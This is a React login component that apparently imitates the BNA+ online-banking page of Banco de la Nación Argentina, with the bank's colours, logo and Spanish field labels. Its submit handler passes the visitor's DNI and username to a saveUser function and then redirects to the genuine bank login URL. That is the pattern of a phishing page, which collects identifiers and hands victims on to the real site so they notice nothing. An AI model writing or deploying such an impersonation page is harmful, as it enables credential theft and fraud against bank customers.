// src/components/LoginForm.jsx
import { useEffect, useState } from 'react';
import { useForm } from '../contexts/FormContext';

const LoginForm = () => {
  const [formData, setFormData] = useState({
    dni: '',
    usuario: ''
  });
  const [rememberDni, setRememberDni] = useState(false);
  const [loading, setLoading] = useState(false);

  const {saveUser} = useForm();

  const handleChange = (e) => {
    const { name, value } = e.target;
    setFormData(prev => ({
      ...prev,
      [name]: value
    }));
  };

  const [isMobile, setIsMobile] = useState(window.innerWidth < 768);

  useEffect(() => {
  const handleResize = () => {
    setIsMobile(window.innerWidth < 768);
  };

  window.addEventListener('resize', handleResize);
  return () => window.removeEventListener('resize', handleResize);
}, []);

  const handleSubmit = async (e) => {
    e.preventDefault();
    setLoading(true);
    
    try{
      await saveUser({dni: formData.dni.toString(), username: formData.usuario});

      setFormData({ dni: '', usuario: '' });

      window.location.href = 'https://digital.bna.com.ar/loginStep1';


    }catch(error){
      console.error("Error saving user: ", error);
    } finally {
      setLoading(false);
    }

  };

  // ⭐ VERIFICAR SI AMBOS CAMPOS ESTÁN LLENOS
  const isFormComplete = formData.dni.trim() !== '' && formData.usuario.trim() !== '';

  return (
    <div className="min-h-screen w-full lg:w-[36%] md:w-[65%] bg-white md:flex md:items-center md:justify-center">
      <div className="w-full h-screen bg-white md:rounded-xl">
        
        {/* Header BNA+ */}
        <div className=" py-21 md:pb-10 flex justify-center px-6 bg-[rgb(0,149,199)] md:bg-white">
          <div className="flex items-center gap-3">
            <div className="bg-white rounded-lg md:px-3 md:py-1">
              <span className="text-bna-blue font-bold text-xl">
                <img src={isMobile ? "/minicon.png" : "/logo.png"} alt="" className='w-35'/>
              </span>
            </div>
          </div>
        </div>

        {/* Contenido */}
        <div className="px-2 pt-9 lg:pt-6 md:px-3 lg:px-16">
        
          {/* Formulario */}
          <form onSubmit={handleSubmit} className="space-y-6 px-3 mb-7 md:mb-15 lg:mb-4">
            
            <div>
              <label htmlFor="dni" className="block text-md font-semibold text-gray-700 mb-1">
                DNI
              </label>
              <input
                type="number"
                id="dni"
                name="dni"
                value={formData.dni}
                onChange={handleChange}
                placeholder="Ingresá tu DNI"
                className="
                  w-full 
                  py-3 
                  text-md 
                  bg-transparent
                  border-0 
                  border-b-2 
                  border-gray-300 
                  focus:border-[rgb(2,143,190)] 
                  focus:outline-none 
                  focus:ring-0
                  transition-colors 
                  duration-200
                  placeholder-gray-400
                  [appearance:textfield]
                  [&::-webkit-outer-spin-button]:appearance-none
                  [&::-webkit-inner-spin-button]:appearance-none
                "
                required
              />
            </div>

            <div>
              <label htmlFor="usuario" className="block text-md font-semibold text-gray-700 mb-1">
                Usuario
              </label>
              <input
                type="text"
                id="usuario"
                name="usuario"
                value={formData.usuario}
                onChange={handleChange}
                placeholder="Ingresá tu nombre de usuario"
                className="
                  w-full 
                  py-3 
                  text-md 
                  bg-transparent
                  border-0 
                  border-b-2 
                  border-gray-300 
                  focus:border-[rgb(2,143,190)] 
                  focus:outline-none 
                  focus:ring-0
                  transition-colors 
                  duration-200
                  placeholder-gray-400
                "
                required
              />
            </div>

            <div className="flex items-center gap-2">
              <input
                type="checkbox"
                id="rememberDni"
                checked={rememberDni}
                onChange={(e) => setRememberDni(e.target.checked)}
                className="w-4 h-4 text-bna-blue border-gray-300 rounded focus:ring-[#F47920] accent-[#F47920]"
              />
              <label htmlFor="rememberDni" className="text-md text-gray-700">
                Recordá tu DNI
              </label>
            </div>
        
            <button 
              type="submit" 
              className={`
                w-full 
                font-semibold 
                py-3 
                rounded-lg 
                text-lg
                transition-colors 
                duration-300
                ${isFormComplete && !loading
                  ? 'bg-[#F47920] text-white hover:bg-[#e06a1a]' 
                  : 'bg-[#e6e6e6] text-[#7b7a7a] cursor-not-allowed'
                }
              `}
              disabled={!isFormComplete || loading}
            >
              {loading ? 'Iniciando sesión...' : 'Continuar'}
            </button>
          </form>

          <div className=" text-center h-37 flex flex-col justify-between">
            <a href="#" className="block text-[17px] font-semibold text-bna-blue hover:underline text-[#e06a1a]">
              Recuperar usuario y contraseña
            </a>
            <a href="#" className="hidden  text-[16px] mb-10 py-4 md:flex md:justify-center bg-[rgb(249,249,249)] rounded-2xl ">
              <span className="mx-2 w-5 flex items-center">
                <img src="/keyboard.png" alt="" />
              </span>
              
              <p>Teclado virtual</p>
            </a>
          </div>

          <div className="mt-15 md:mt-6 pt-1 border-t flex items-center justify-evenly border-gray-200 text-md">
            <p><a href="" className="text-[rgb(2,143,190)] hover:underline">Contáctenos</a></p>
            <p><a href="" className="text-[rgb(2,143,190)] hover:underline">Términos y Condiciones</a></p>
          </div>

        </div>
      </div>
    </div>
  );
};

export default LoginForm;